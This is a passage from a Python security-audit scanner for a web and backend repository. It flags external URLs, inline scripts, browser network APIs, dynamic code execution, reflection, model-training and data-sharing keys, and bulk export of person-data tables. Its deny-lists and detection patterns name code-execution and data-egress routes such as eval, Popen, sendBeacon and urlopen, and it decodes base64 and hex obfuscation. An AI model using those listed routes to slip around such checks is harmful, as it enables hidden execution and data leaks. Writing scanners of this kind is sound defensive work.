    "tel:555-0100",
    "/emergency-help",
})
ALLOWED_WEB_INDEX_SCRIPTS: frozenset[str] = frozenset({
    "/src/main.tsx",
})


def _is_external_or_whatwg_host_url(raw: str) -> bool:
    """Detect absolute URLs, scheme-relative //host, and WHATWG backslash /\\host."""
    # Strip ASCII tabs/CR/LF and leading/trailing C0 controls + spaces per WHATWG URL Standard.
    cleaned = re.sub(r"[\t\r\n]", "", raw).strip(" \x00-\x1f")
    if not cleaned:
        return False
    # WHATWG special-scheme parser normalizes backslashes in authority-relative URLs.
    slash_norm = cleaned.replace("\\", "/")
    if slash_norm.startswith("//"):
        return True
    low = slash_norm.lower()
    if re.match(r"^[a-z][a-z0-9+.-]*:", low):
        return True
    return False


class _IndexHTMLAuditor(html.parser.HTMLParser):
    def __init__(self, source: str, *, strict_index: bool = True) -> None:
        super().__init__(convert_charrefs=True)
        self.source = source
        self.strict_index = strict_index
        self.findings: list[str] = []
        self._in_script = False
        self._script_buf: list[str] = []
        self._in_style = False
        self._style_buf: list[str] = []

    def handle_starttag(self, tag: str, attrs: list[tuple[str, str | None]]) -> None:
        t = tag.lower()
        attr_map = {k.lower(): (v or "") for k, v in attrs}
        if t in ("iframe", "object", "embed", "applet", "base", "form"):
            self.findings.append(f"{self.source}: forbidden HTML tag <{t}>")

        for k, v in attr_map.items():
            if k.startswith("on"):
                self.findings.append(
                    f"{self.source}: inline event handler {k!r} on <{t}>"
                )
            if k in ("ping",):
                self.findings.append(
                    f"{self.source}: forbidden ping attribute on <{t}>"
                )
            if k in ("href", "src", "action", "formaction", "poster", "data", "cite", "xlink:href"):
                self._check_url_attr(t, k, v)
            if k == "srcset":
                for candidate in v.split(","):
                    url_part = candidate.strip().split(" ", 1)[0]
                    self._check_url_attr(t, k, url_part)

        if t == "meta" and attr_map.get("http-equiv", "").strip().lower() == "refresh":
            content = attr_map.get("content", "")
            self.findings.append(
                f"{self.source}: forbidden <meta http-equiv='refresh'> ({content!r})"
            )
        if t == "script":
            self._in_script = True
            self._script_buf = []
            src = attr_map.get("src")
            if src is None:
                self.findings.append(f"{self.source}: inline <script> without src")
            elif self.strict_index and src not in ALLOWED_WEB_INDEX_SCRIPTS:
                self.findings.append(
                    f"{self.source}: unallowlisted <script src={src!r}>"
                )
            elif not self.strict_index:
                self.findings.append(
                    f"{self.source}: unexpected <script src={src!r}> in non-index HTML"
                )
        if t == "style":
            self._in_style = True
            self._style_buf = []

    def _check_url_attr(self, tag: str, attr: str, value: str) -> None:
        cleaned = re.sub(r"[\t\r\n]", "", value).strip(" \x00-\x1f")
        if not cleaned:
            return
        if tag == "a" and attr == "href" and self.strict_index:
            if cleaned in ALLOWED_WEB_INDEX_HREFS:
                return
            # Even if a future same-origin route is added, forbid WHATWG backslash,
            # protocol-relative //, or any scheme!
            if _is_external_or_whatwg_host_url(cleaned) or "\\" in cleaned:
                self.findings.append(
                    f"{self.source}: external or WHATWG-backslash URL in <a href={value!r}>"
                )
                return
            if not re.fullmatch(r"/[A-Za-z0-9._/-]*", cleaned) or cleaned.startswith("//"):
                self.findings.append(
                    f"{self.source}: unallowlisted <a href={value!r}>"
                )
                return
            return
        if tag == "script" and attr == "src":
            if _is_external_or_whatwg_host_url(cleaned) or "\\" in cleaned:
                self.findings.append(
                    f"{self.source}: external/WHATWG-backslash <script src={value!r}>"
                )
            return
        if _is_external_or_whatwg_host_url(cleaned) or "\\" in cleaned:
            self.findings.append(
                f"{self.source}: external or WHATWG-backslash URL in <{tag} {attr}={value!r}>"
            )

    def handle_data(self, data: str) -> None:
        if self._in_script:
            self._script_buf.append(data)
        if self._in_style:
            self._style_buf.append(data)

    def handle_endtag(self, tag: str) -> None:
        t = tag.lower()
        if t == "script":
            body = "".join(self._script_buf).strip()
            if body:
                self.findings.append(f"{self.source}: non-empty inline <script> body")
            self._in_script = False
        if t == "style":
            body = "".join(self._style_buf)
            self.findings.extend(scan_web_css(body, source=f"{self.source}<style>"))
            self._in_style = False


def scan_index_html(text: str, source: str = "web/index.html", *, strict_index: bool = True) -> list[str]:
    auditor = _IndexHTMLAuditor(source, strict_index=strict_index)
    auditor.feed(text)
    auditor.close()
    return auditor.findings


_CSS_URL_RE = re.compile(r"url\(\s*(?:'([^']*)'|\"([^\"]*)\"|([^)]*))\s*\)", re.I)
_CSS_IMPORT_RE = re.compile(r"@import\s+(?:url\(\s*)?(?:'([^']*)'|\"([^\"]*)\"|([^\s;)]+))", re.I)


def scan_web_css(text: str, source: str = "web/src/tokens.css") -> list[str]:
    findings: list[str] = []
    # Strip CSS comments first so prose comments don't cause false positives.
    cleaned = re.sub(r"/\*.*?\*/", "", text, flags=re.S)
    for m in _CSS_URL_RE.finditer(cleaned):
        val = (m.group(1) or m.group(2) or m.group(3) or "").strip()
        if _is_external_or_whatwg_host_url(val) or "\\" in val:
            findings.append(f"{source}: external/WHATWG CSS url({val!r})")
    for m in _CSS_IMPORT_RE.finditer(cleaned):
        val = (m.group(1) or m.group(2) or m.group(3) or "").strip()
        if _is_external_or_whatwg_host_url(val) or "\\" in val:
            findings.append(f"{source}: external/WHATWG CSS @import {val!r}")
    return findings


def iter_shipped_web_files(root: pathlib.Path = REPO_ROOT) -> list[pathlib.Path]:
    """Return EVERY shipped file under web/ (including .mts, .cts, .css, public/, vendor/, vite.config.*)."""
    web_dir = root / "web"
    if not web_dir.exists():
        return []
    out: list[pathlib.Path] = []
    for path in sorted(web_dir.rglob("*")):
        if not path.is_file():
            continue
        rel = path.relative_to(root)
        rel_posix = rel.as_posix()
        if "node_modules" in rel.parts or "dist" in rel.parts:
            continue
        if len(rel.parts) == 2 and rel.name in _WEB_ROOT_META_FILES:
            continue
        if _WEB_TEST_ONLY_FILE_RE.search(rel.name):
            continue
        # Exact audited single test fixture — NEVER skipped for any other .fixture.* file!
        if rel_posix == _WEB_AUDITED_TEST_FIXTURE_PATH:
            continue
        out.append(path)
    return out


_TS_AST_SCANNER_JS = r"""
const fs = require('fs');
const path = require('path');
const payload = JSON.parse(fs.readFileSync(0, 'utf8'));
const ts = require(payload.tsPath);

const SRC_ALLOWED_IMPORTS = new Set([
  'react',
  'react-dom/client',
  '@tanstack/react-router',
]);
const VITE_ALLOWED_IMPORTS = new Set([
  'vite',
  '@vitejs/plugin-react',
]);
const FORBIDDEN_NET_IDS = new Set([
  'XMLHttpRequest',
  'WebSocket',
  'EventSource',
  'Worker',
  'SharedWorker',
]);
const FORBIDDEN_PROP_NAMES = new Set([
  'sendBeacon',
  'serviceWorker',
]);
const FORBIDDEN_KEYS = new Set([
  'allow_training',
  'train_on_data',
  'enable_training',
  'training_opt_in',
  'opt_in_training',
  'data_sharing',
  'share_data',
  'share_prompts',
  'feedback_opt_in',
  'fine_tune',
  'fine_tuning',
  'x-openai-data-sharing',
  'x-anthropic-data-sharing',
  'x-allow-training',
  'x-train-on-data',
]);

function isExternalOrWhatwgUrl(raw) {
  const cleaned = String(raw).replace(/[\t\r\n]/g, '').trim();
  if (!cleaned) return false;
  const norm = cleaned.replace(/\\/g, '/');
  if (norm.startsWith('//')) return true;
  if (/^(https?|wss?|ftp|file):\/\//i.test(norm)) return true;
  if (/^javascript:/i.test(norm)) return true;
  return false;
}

function isRelativeTestOrFixtureImport(spec) {
  if (!spec.startsWith('.')) return false;
  const low = spec.toLowerCase();
  if (/(^|[./])(test|spec|fixture)([./?]|$)/.test(low)) return true;
  if (low.includes('node_modules')) return true;
  return false;
}

function getScriptKind(relPath) {
  const ext = path.extname(relPath).toLowerCase();
  if (ext === '.tsx') return ts.ScriptKind.TSX;
  if (ext === '.jsx') return ts.ScriptKind.JSX;
  if (ext === '.js' || ext === '.mjs' || ext === '.cjs') return ts.ScriptKind.JS;
  return ts.ScriptKind.TS;
}

const findings = [];

for (const item of payload.files) {
  const rel = item.rel;
  const content = item.content;
  const isViteConfig = rel === 'web/vite.config.ts' || rel === 'web/vite.config.js' || rel === 'web/vite.config.mts';
  const allowedBare = isViteConfig ? VITE_ALLOWED_IMPORTS : SRC_ALLOWED_IMPORTS;
  const sf = ts.createSourceFile(rel, content, ts.ScriptTarget.Latest, true, getScriptKind(rel));

  function report(node, msg) {
    const pos = sf.getLineAndCharacterOfPosition(node.getStart(sf));
    findings.push(`${rel}:L${pos.line + 1}: ${msg}`);
  }

  function checkImportSpec(node, spec) {
    if (spec.startsWith('.')) {
      if (isRelativeTestOrFixtureImport(spec)) {
        report(node, `forbidden import of test/spec/fixture module ${JSON.stringify(spec)}`);
      }
      return;
    }
    if (!allowedBare.has(spec)) {
      report(node, `unallowlisted package import ${JSON.stringify(spec)}`);
    }
  }

  function checkStringValue(node, text) {
    if (isViteConfig && text === 'http://127.0.0.1:8000') {
      return;
    }
    if (isExternalOrWhatwgUrl(text)) {
      report(node, `external or WHATWG-backslash URL literal ${JSON.stringify(text)}`);
    }
    const low = text.toLowerCase();
    if (/\/(?:v1\/)?(?:fine[_-]?tun|uploads|datasets|telemetry|ingest)/.test(low)) {
      report(node, `forbidden training/telemetry path literal ${JSON.stringify(text)}`);
    }
  }

  function resolveStaticStr(node) {
    if (ts.isStringLiteral(node) || ts.isNoSubstitutionTemplateLiteral(node)) {
      return node.text;
    }
    if (ts.isBinaryExpression(node) && node.operatorToken.kind === ts.SyntaxKind.PlusToken) {
      const l = resolveStaticStr(node.left);
      const r = resolveStaticStr(node.right);
      if (l !== null && r !== null) return l + r;
    }
    if (ts.isParenthesizedExpression(node)) {
      return resolveStaticStr(node.expression);
    }
    return null;
  }

  function visit(node) {
    if (ts.isBinaryExpression(node) && node.operatorToken.kind === ts.SyntaxKind.PlusToken) {
      const folded = resolveStaticStr(node);
      if (folded !== null) {
        checkStringValue(node, folded);
      }
    }
    if (ts.isElementAccessExpression(node) && node.argumentExpression) {
      const key = resolveStaticStr(node.argumentExpression);
      if (key && (FORBIDDEN_NET_IDS.has(key) || FORBIDDEN_PROP_NAMES.has(key) || key === 'fetch')) {
        report(node, `forbidden computed browser network access [${JSON.stringify(key)}]`);
      }
    }
    if (ts.isImportDeclaration(node) || ts.isExportDeclaration(node)) {
      if (node.moduleSpecifier && ts.isStringLiteral(node.moduleSpecifier)) {
        checkImportSpec(node, node.moduleSpecifier.text);
      }
    }
    if (ts.isCallExpression(node)) {
      if (node.expression.kind === ts.SyntaxKind.ImportKeyword) {
        report(node, 'forbidden dynamic import() in shipped web code');
      }
      if (ts.isIdentifier(node.expression)) {
        const fn = node.expression.text;
        if (fn === 'require' || fn === 'eval' || fn === 'Function') {
          report(node, `forbidden dynamic call ${fn}()`);
        }
        if (fn === 'fetch' && node.arguments.length > 0) {
          const arg0 = node.arguments[0];
          if (ts.isStringLiteral(arg0) || ts.isNoSubstitutionTemplateLiteral(arg0)) {
            if (!arg0.text.startsWith('/api/')) {
              report(node, `fetch() target must start with /api/, got ${JSON.stringify(arg0.text)}`);
            }
          } else if (ts.isTemplateExpression(arg0)) {
            if (!arg0.head.text.startsWith('/api/')) {
              report(node, `fetch() template target must start with /api/, got ${JSON.stringify(arg0.head.text)}`);
            }
          }
        }
      }
      if (ts.isPropertyAccessExpression(node.expression)) {
        const prop = node.expression.name.text;
        if (FORBIDDEN_PROP_NAMES.has(prop)) {
          report(node, `forbidden browser egress API .${prop}()`);
        }
        if (prop === 'createElement' && node.arguments.length > 0 && ts.isStringLiteral(node.arguments[0])) {
          const tag = node.arguments[0].text.toLowerCase();
          if (tag === 'script' || tag === 'iframe') {
            report(node, `forbidden dynamic document.createElement(${JSON.stringify(tag)})`);
          }
        }
      }
    }
    if (ts.isNewExpression(node)) {
      if (ts.isIdentifier(node.expression)) {
        const cls = node.expression.text;
        if (FORBIDDEN_NET_IDS.has(cls) || cls === 'Function') {
          report(node, `forbidden constructor new ${cls}()`);
        }
      }
    }
    if (ts.isIdentifier(node) && FORBIDDEN_NET_IDS.has(node.text)) {
      // Avoid double-reporting direct new X()
      if (!(node.parent && ts.isNewExpression(node.parent) && node.parent.expression === node)) {
        report(node, `forbidden browser network symbol ${node.text}`);
      }
    }
    if (ts.isPropertyAssignment(node)) {
      let keyText = null;
      if (ts.isIdentifier(node.name) || ts.isStringLiteral(node.name)) {
        keyText = node.name.text.toLowerCase();
      }
      if (keyText && FORBIDDEN_KEYS.has(keyText)) {
        report(node, `forbidden training/sharing property ${JSON.stringify(keyText)}`);
      }
    }
    if (ts.isStringLiteral(node) || ts.isNoSubstitutionTemplateLiteral(node)) {
      // Skip module specifiers (already checked above)
      const p = node.parent;
      const isModSpec = p && (ts.isImportDeclaration(p) || ts.isExportDeclaration(p)) && p.moduleSpecifier === node;
      if (!isModSpec) {
        checkStringValue(node, node.text);
      }
    }
    if (ts.isTemplateExpression(node)) {
      checkStringValue(node, node.head.text);
      for (const span of node.templateSpans) {
        checkStringValue(span, span.literal.text);
      }
    }
    ts.forEachChild(node, visit);
  }

  visit(sf);
}

process.stdout.write(JSON.stringify(findings));
"""


def _typescript_module_path(root: pathlib.Path = REPO_ROOT) -> pathlib.Path:
    ts_path = root / "web" / "node_modules" / "typescript"
    if not ts_path.exists():
        raise AssertionError(
            f"web/node_modules/typescript is required (zero skipped TS tests): missing at {ts_path}"
        )
    return ts_path


def scan_web_js_ts_batch(
    files: list[tuple[str, str]],
    *,
    root: pathlib.Path = REPO_ROOT,
) -> list[str]:
    """Scan a batch of (rel_posix_path, source_text) TS/JS files via the real TS compiler API."""
    if not files:
        return []
    ts_path = _typescript_module_path(root)
    payload = json.dumps({
        "tsPath": str(ts_path),
        "files": [{"rel": r, "content": c} for r, c in files],
    })
    proc = subprocess.run(
        ["node", "-e", _TS_AST_SCANNER_JS],
        input=payload,
        capture_output=True,
        text=True,
        timeout=30,
        check=False,
    )
    if proc.returncode != 0:
        raise RuntimeError(
            f"TypeScript AST scanner failed (rc={proc.returncode}): {proc.stderr.strip()}"
        )
    return json.loads(proc.stdout)


def scan_web_tree(root: pathlib.Path = REPO_ROOT) -> list[str]:
    findings: list[str] = []
    js_ts_batch: list[tuple[str, str]] = []
    for path in iter_shipped_web_files(root):
        rel_posix = path.relative_to(root).as_posix()
        suffix = path.suffix.lower()
        if rel_posix.startswith("web/vendor/") or rel_posix.startswith("web/public/"):
            # Any file dropped into web/vendor/ or web/public/ is scanned AND
            # unexpected executable/script assets fail closed.
            if suffix not in _WEB_CODE_SUFFIXES and suffix not in (".css", ".html", ".htm", ".json"):
                findings.append(
                    f"{rel_posix}: unallowlisted asset under web/public or web/vendor"
                )
                continue
        if suffix in _WEB_CODE_SUFFIXES:
            js_ts_batch.append((rel_posix, path.read_text(encoding="utf-8")))
        elif suffix == ".css":
            findings.extend(scan_web_css(path.read_text(encoding="utf-8"), source=rel_posix))
        elif suffix in (".html", ".htm"):
            findings.extend(
                scan_index_html(
                    path.read_text(encoding="utf-8"),
                    source=rel_posix,
                    strict_index=(rel_posix == "web/index.html"),
                )
            )
        elif suffix == ".json":
            # Ensure JSON data assets carry no external URLs.
            raw = path.read_text(encoding="utf-8")
            try:
                parsed = json.loads(raw)
            except Exception as exc:
                findings.append(f"{rel_posix}: invalid JSON ({type(exc).__name__})")
                continue
            stack = [parsed]
            while stack:
                item = stack.pop()
                if isinstance(item, str):
                    if _is_external_or_whatwg_host_url(item):
                        findings.append(f"{rel_posix}: external URL in JSON data {item!r}")
                elif isinstance(item, dict):
                    stack.extend(item.keys())
                    stack.extend(item.values())
                elif isinstance(item, list):
                    stack.extend(item)
        else:
            findings.append(f"{rel_posix}: unallowlisted shipped web file type {suffix!r}")

    findings.extend(scan_web_js_ts_batch(js_ts_batch, root=root))
    return findings


# ---------------------------------------------------------------------------
# 4. Closed Python Import, Reflection, Payload, Seam & Invariant D Scanner
# ---------------------------------------------------------------------------

ALLOWED_PACKAGES_TOP_IMPORTS: frozenset[str] = frozenset({
    "__future__", "argparse", "base64", "collections", "contextlib", "copy",
    "dataclasses", "datetime", "decimal", "enum", "fastapi", "fcntl",
    "functools", "hashlib", "hmac", "html", "http", "inspect", "ipaddress",
    "json", "logging", "math", "os", "packages", "pathlib", "psycopg",
    "pydantic", "re", "secrets", "shutil", "signal", "socket", "sqlite3",
    "starlette", "stat", "subprocess", "sys", "tempfile", "threading", "time",
    "types", "typing", "unicodedata", "urllib", "uuid", "zoneinfo",
    # Local sibling import in packages/spine/operations/beat_watch.py
    "alert_port",
})

ALLOWED_EVALS_TOP_IMPORTS: frozenset[str] = frozenset({
    "__future__", "argparse", "ast", "collections", "concurrent", "contextlib",
    "copy", "dataclasses", "datetime", "decimal", "evals", "fcntl", "fractions",
    "functools", "hashlib", "http", "importlib", "json", "math", "os",
    "packages", "pathlib", "psycopg", "pydantic", "re", "road", "shlex",
    "signal", "stat", "statistics", "subprocess", "sys", "tempfile",
    "threading", "time", "types", "typing", "unicodedata", "urllib", "uuid",
})

# Exact audited caller allowlists for egress / subprocess / model seams:
ALLOWED_SOCKET_IMPORTERS: frozenset[str] = frozenset({
    "packages/spine/understand/client.py",
    "packages/spine/notify/wire_transport.py",
    "packages/spine/operations/alert_port.py",
})
ALLOWED_HTTP_CLIENT_IMPORTERS: frozenset[str] = frozenset({
    "packages/spine/understand/client.py",
    "evals/tranche/adversarial_eval.py",  # except http.client.HTTPException only
})
ALLOWED_URLLIB_REQUEST_IMPORTERS: frozenset[str] = frozenset({
    "packages/spine/api/app.py",  # parse_http_list only
    "packages/spine/api/oidc.py",
    "packages/spine/proof/tsa.py",
    "evals/tranche/canary62.py",
})
ALLOWED_SUBPROCESS_IMPORTERS: frozenset[str] = frozenset({
    "packages/spine/proof/tsa.py",
    "packages/spine/proof/verify.py",
    "packages/spine/store/anchor.py",
    "packages/spine/worker.py",
    "evals/run_evals.py",
    "evals/statespec_shards.py",
    "evals/tranche/canary62.py",
})
ALLOWED_IMPORTLIB_IMPORTERS: frozenset[str] = frozenset({
    "evals/tranche/adversarial_eval.py",
    "evals/tranche/honesty.py",
    "evals/tranche/run_tranche.py",
})

# Exact caller allowlists for internal egress/model/export modules:
ALLOWED_WIRE_TRANSPORT_IMPORTERS: frozenset[str] = frozenset({
    "packages/spine/notify/twilio_shape.py",
})
ALLOWED_OIDC_IMPORTERS: frozenset[str] = frozenset({
    "packages/spine/api/session.py",
})
ALLOWED_TSA_IMPORTERS: frozenset[str] = frozenset()
ALLOWED_WRITE_EXPORT_IMPORTERS: frozenset[str] = frozenset({
    "packages/spine/worker.py",
})
ALLOWED_UNDERSTAND_PROVIDER_IMPORTERS: dict[str, frozenset[str]] = {
    "packages/spine/understand/router.py": frozenset({
        "make_anthropic_call", "make_openai_compat_call",
    }),
    "packages/spine/understand/pipeline.py": frozenset({
        "chars_in_events",
    }),
}
ALLOWED_UNDERSTAND_CLIENT_IMPORTERS: dict[str, frozenset[str]] = {
    "packages/spine/understand/provider.py": frozenset({
        "ANTHROPIC", "OPENAI_COMPAT", "CallResult",
        "_require_positive_int", "_require_positive_timeout", "stream_call",
    }),
    "packages/spine/understand/pipeline.py": frozenset({
        "ABORT_CAUSES", "CallAborted", "CallResult",
        "ProviderStreamError", "StreamTruncated",
    }),
    "packages/spine/understand/router.py": frozenset({
        "_require_positive_int", "_require_positive_timeout",
    }),
    "evals/tranche/pipeline_observation.py": frozenset({"ABORT_CAUSES"}),
    "evals/tranche/probe_dag.py": frozenset({"CallAborted"}),
    "evals/tranche/u7_capture.py": frozenset({"CallResult"}),
}
# Exact two eval modules that do `from packages.spine.understand import client`
# solely for exception/constant attribute reads (never `stream_call`):
ALLOWED_EVAL_CLIENT_MODULE_IMPORTERS: frozenset[str] = frozenset({
    "evals/tranche/adversarial_eval.py",
    "evals/tranche/grade_private_twin.py",
})
# Exact single audited eval import of a helper from packages.spine.tests:
ALLOWED_EVAL_TEST_IMPORTS: frozenset[tuple[str, str, str]] = frozenset({
    ("evals/tranche/grade_private_twin.py", "packages.spine.tests", "corpus_harness"),
})

# Unconditionally forbidden reflection/code-exec builtins anywhere in shipped code:
FORBIDDEN_BUILTINS: frozenset[str] = frozenset({
    "globals", "locals", "eval", "exec", "compile", "__import__",
    "setattr", "delattr",
})
# Exact audited sites where `vars(...)` is permitted (never subscripted/called):
ALLOWED_VARS_SITES: frozenset[tuple[str, str]] = frozenset({
    ("packages/spine/notify/living_candidate.py", "_record"),
    ("evals/tranche/run_tranche.py", "claim_fields"),
})
# Exact audited sites where dynamic (non-literal) `getattr(obj, var)` is permitted:
ALLOWED_DYNAMIC_GETATTR_FILES: frozenset[str] = frozenset({
    "packages/spine/notify/living_candidate.py",
    "packages/spine/operations/beat_watch.py",
    "packages/spine/workorder/contract.py",
    "packages/spine/workorder/store.py",
})
# Exact single audited dunder `getattr` in the codebase:
ALLOWED_DUNDER_GETATTR_SITES: frozenset[tuple[str, str]] = frozenset({
    ("packages/spine/understand/contracts.py", "__pydantic_private__"),
})
FORBIDDEN_REFLECTION_DUNDERS: frozenset[str] = frozenset({
    "__builtins__", "__globals__", "__subclasses__", "__import__",
    "__bases__", "__loader__", "__spec__", "__code__", "__closure__",
    "__func__", "__getattribute__", "__delattr__",
})
ALLOWED_SYS_MODULES_FILES: frozenset[str] = frozenset({
    "evals/tranche/honesty.py",
    "evals/tranche/run_tranche.py",
})
ALLOWED_ROUTER_PROVIDERS: dict[str, tuple[str, int, str, str, str]] = {
    "anthropic": ("api.anthropic.com", 443, "/v1/messages", "anthropic", "ANTHROPIC_API_KEY"),
    "moonshot": ("api.moonshot.ai", 443, "/v1/chat/completions", "openai_compat", "MOONSHOT_API_KEY"),
    "fireworks": ("api.fireworks.ai", 443, "/inference/v1/chat/completions", "openai_compat", "FIREWORKS_API_KEY"),
}

FORBIDDEN_GETATTR_NAMES: frozenset[str] = frozenset({
    "modules", "builtins", "__builtins__", "__import__", "__globals__",
    "__subclasses__", "__dict__", "__loader__", "__spec__",
    "urlopen", "Request", "build_opener", "HTTPConnection", "HTTPSConnection",
    "socket", "create_connection", "stream_call", "make_anthropic_call",
    "make_openai_compat_call", "build_call", "run", "Popen", "system",
    "popen", "open", "fdopen", "write", "write_text", "write_bytes",
    "write_export", "import_module", "spec_from_file_location",
})

# Forbidden model-training / data-sharing keys, headers & endpoint paths:
FORBIDDEN_TRAINING_KEYS: frozenset[str] = frozenset({
    "store",
    "allow_training",
    "train_on_data",
    "enable_training",
    "training_opt_in",
    "opt_in_training",
    "data_sharing",
    "share_data",
    "share_prompts",
    "feedback_opt_in",
    "log_prompts",
    "retain_prompts",
    "fine_tune",
    "fine_tuning",
    "training_file",
    "validation_file",
    "hyperparameters",
})
FORBIDDEN_TRAINING_HEADERS: frozenset[str] = frozenset({
    "x-openai-data-sharing",
    "x-anthropic-data-sharing",
    "x-fireworks-data-sharing",
    "x-allow-training",
    "x-train-on-data",
    "x-data-sharing",
    "x-opt-in-training",
    "x-feedback-opt-in",
})
_FORBIDDEN_TRAINING_PATH_RE = re.compile(
    r"(?:^|/)(?:v1/)?(?:fine[_-]?tun(?:ing|es?)?|uploads|datasets|telemetry|training)(?:/|$)",
    re.I,
)

# Invariant D: Person-data tables (explicitly includes console.queue & spine.events!)
PERSON_DATA_TABLES: frozenset[str] = frozenset({
    "spine.reports",
    "console.queue",
    "spine.events",
    "spine.event_staging",
    "spine.report_attachments",
    "spine.people",
    "spine.members",
    "spine.member_contacts",
    "spine.contact_channels",
    "spine.record_requests",
    "spine.appeals",
    "spine.notices",
    "spine.message_deliveries",
})
_PERSON_TABLE_RE = re.compile(
    r"\b(?:" + "|".join(re.escape(t) for t in sorted(PERSON_DATA_TABLES)) + r")\b",
    re.I,
)
_SQL_COPY_TO_RE = re.compile(
    r"\bCOPY\b[\s\S]{0,200}\bTO\b",
    re.I,
)

# Audited functions allowed to write ephemeral files inside zero-arg TemporaryDirectory():
ALLOWED_EPHEMERAL_TEMPDIR_WRITE_FUNCS: dict[str, frozenset[str]] = {
    "packages/spine/worker.py": frozenset({
        "_checkpoint_over", "_terminal", "sign",
    }),
    "packages/spine/store/anchor.py": frozenset({
        "_validate_ca_pem", "_imprint_algorithm_refusal",
        "token_refusal", "verify_reply", "sign", "_write_ca_file",
    }),
}


# ---------------------------------------------------------------------------
# Unified Expression Resolver (handles PEP 750 TemplateStr, MatchAs, slices,
# bytes.fromhex().decode(), base64, reversed, joins — shared by Pass 1 & 2!)
# ---------------------------------------------------------------------------

def _is_docstring_expr(stmt: ast.stmt, idx: int) -> bool:
    return (
        idx == 0
        and isinstance(stmt, ast.Expr)
        and isinstance(stmt.value, ast.Constant)
        and isinstance(stmt.value.value, str)
    )


def _strip_docstrings_nodes(tree: ast.AST) -> set[int]:
    """Return node ids of module/class/function docstring Expr nodes."""
    doc_ids: set[int] = set()
    for node in ast.walk(tree):
        if isinstance(node, (ast.Module, ast.ClassDef, ast.FunctionDef, ast.AsyncFunctionDef)):
            if node.body and _is_docstring_expr(node.body[0], 0):
                doc_ids.add(id(node.body[0]))
                doc_ids.add(id(node.body[0].value))
    return doc_ids


def _resolve_int(node: ast.AST) -> int | None:
    if isinstance(node, ast.Constant) and type(node.value) is int:
        return node.value
    if isinstance(node, ast.UnaryOp) and isinstance(node.op, ast.USub):
        v = _resolve_int(node.operand)
        return -v if v is not None else None
    if isinstance(node, ast.UnaryOp) and isinstance(node.op, ast.UAdd):
        return _resolve_int(node.operand)
    return None


def _resolve_str_values(
    node: ast.AST,
    env: dict[str, set[str]],
    *,
    depth: int = 0,
) -> tuple[set[str], bool]:
    """Unified string expression resolver.

    Returns `(resolved_strings, is_dynamic)`.
    Used identically by Pass-1 table discovery, Pass-2 SQL/COPY checks, and
    payload/header/URL checks so there is ZERO Pass-1 / Pass-2 divergence.
    """
    if depth > 12:
        return set(), True

    if isinstance(node, ast.Constant):
        if isinstance(node.value, str):
            return {node.value}, False
        if isinstance(node.value, (bytes, bytearray)):
            try:
                return {bytes(node.value).decode("utf-8", "replace")}, False
            except Exception:
                return set(), True
        return set(), False

    if isinstance(node, ast.Name):
        vals = env.get(node.id)
        if vals:
            return set(vals), False
        return set(), True

    # PEP 750 Python 3.14 ast.TemplateStr (`t"st{'ore'}"`) & ast.JoinedStr (`f"..."`)
    if isinstance(node, ast.JoinedStr) or (
        _AST_TEMPLATE_STR is not None and isinstance(node, _AST_TEMPLATE_STR)
    ):
        acc = {""}
        any_dyn = False
        for part in node.values:
            if isinstance(part, ast.Constant) and isinstance(part.value, str):
                acc = {a + part.value for a in acc}
            elif isinstance(part, ast.FormattedValue) or (
                _AST_INTERPOLATION is not None and isinstance(part, _AST_INTERPOLATION)
            ):
                pvals, pdyn = _resolve_str_values(part.value, env, depth=depth + 1)
                if pdyn or not pvals:
                    any_dyn = True
                    # Still preserve surrounding literal fragments for partial match checks
                    acc = {a + "<DYN>" for a in acc}
                else:
                    acc = {a + p for a in acc for p in list(pvals)[:8]}
            else:
                any_dyn = True
        return acc, any_dyn

    if isinstance(node, ast.BinOp) and isinstance(node.op, ast.Add):
        lvals, ldyn = _resolve_str_values(node.left, env, depth=depth + 1)
        rvals, rdyn = _resolve_str_values(node.right, env, depth=depth + 1)
        if lvals and rvals:
            return {a + b for a in list(lvals)[:8] for b in list(rvals)[:8]}, (ldyn or rdyn)
        return lvals | rvals, True

    if isinstance(node, ast.Subscript) and isinstance(node.slice, ast.Slice):
        bvals, bdyn = _resolve_str_values(node.value, env, depth=depth + 1)
        lo = _resolve_int(node.slice.lower) if node.slice.lower is not None else None
        hi = _resolve_int(node.slice.upper) if node.slice.upper is not None else None
        st = _resolve_int(node.slice.step) if node.slice.step is not None else None
        if (
            (node.slice.lower is None or lo is not None)
            and (node.slice.upper is None or hi is not None)
            and (node.slice.step is None or st is not None)
            and st != 0
            and bvals
        ):
            return {v[slice(lo, hi, st)] for v in bvals}, bdyn
        return set(), True

    if isinstance(node, ast.Call):
        fn = node.func
        # chr(n)
        if isinstance(fn, ast.Name) and fn.id == "chr" and len(node.args) == 1:
            code = _resolve_int(node.args[0])
            if code is not None and 0 <= code <= 0x10FFFF:
                return {chr(code)}, False
            return set(), True

        # bytes.fromhex("...") / bytearray.fromhex("...")
        if (
            isinstance(fn, ast.Attribute)
            and fn.attr == "fromhex"
            and isinstance(fn.value, ast.Name)
            and fn.value.id in ("bytes", "bytearray")
            and len(node.args) == 1
        ):
            avals, adyn = _resolve_str_values(node.args[0], env, depth=depth + 1)
            out: set[str] = set()
            for a in avals:
                try:
                    out.add(bytes.fromhex(a).decode("utf-8", "replace"))
                except ValueError:
                    pass
            return out, (adyn or not out)

        # base64.b64decode / urlsafe_b64decode / b32decode / b16decode
        if isinstance(fn, ast.Attribute) and fn.attr in (
            "b64decode", "urlsafe_b64decode", "b32decode", "b16decode",
        ) and len(node.args) >= 1:
            avals, adyn = _resolve_str_values(node.args[0], env, depth=depth + 1)
            decoder = getattr(base64, fn.attr)
            out = set()
            for a in avals:
                try:
                    out.add(decoder(a.encode("ascii")).decode("utf-8", "replace"))
                except (ValueError, binascii.Error, UnicodeEncodeError):
                    pass
            return out, (adyn or not out)

        # codecs.decode(s, "rot_13" | "hex" | ...)
        if (
            isinstance(fn, ast.Attribute)
            and fn.attr == "decode"
            and isinstance(fn.value, ast.Name)
            and fn.value.id == "codecs"
            and len(node.args) == 2
        ):
            svals, sdyn = _resolve_str_values(node.args[0], env, depth=depth + 1)
            evals, edyn = _resolve_str_values(node.args[1], env, depth=depth + 1)
            out = set()
            for s in svals:
                for enc in evals:
                    try:
                        res = codecs.decode(s, enc)
                        if isinstance(res, bytes):
                            res = res.decode("utf-8", "replace")
                        if isinstance(res, str):
                            out.add(res)
                    except Exception:
                        pass
            return out, (sdyn or edyn or not out)

        # expr.decode(...) / .encode(...) / .lower() / .upper() / .strip() / .replace(...) / .join(...)
        if isinstance(fn, ast.Attribute):
            if fn.attr in ("decode", "encode"):
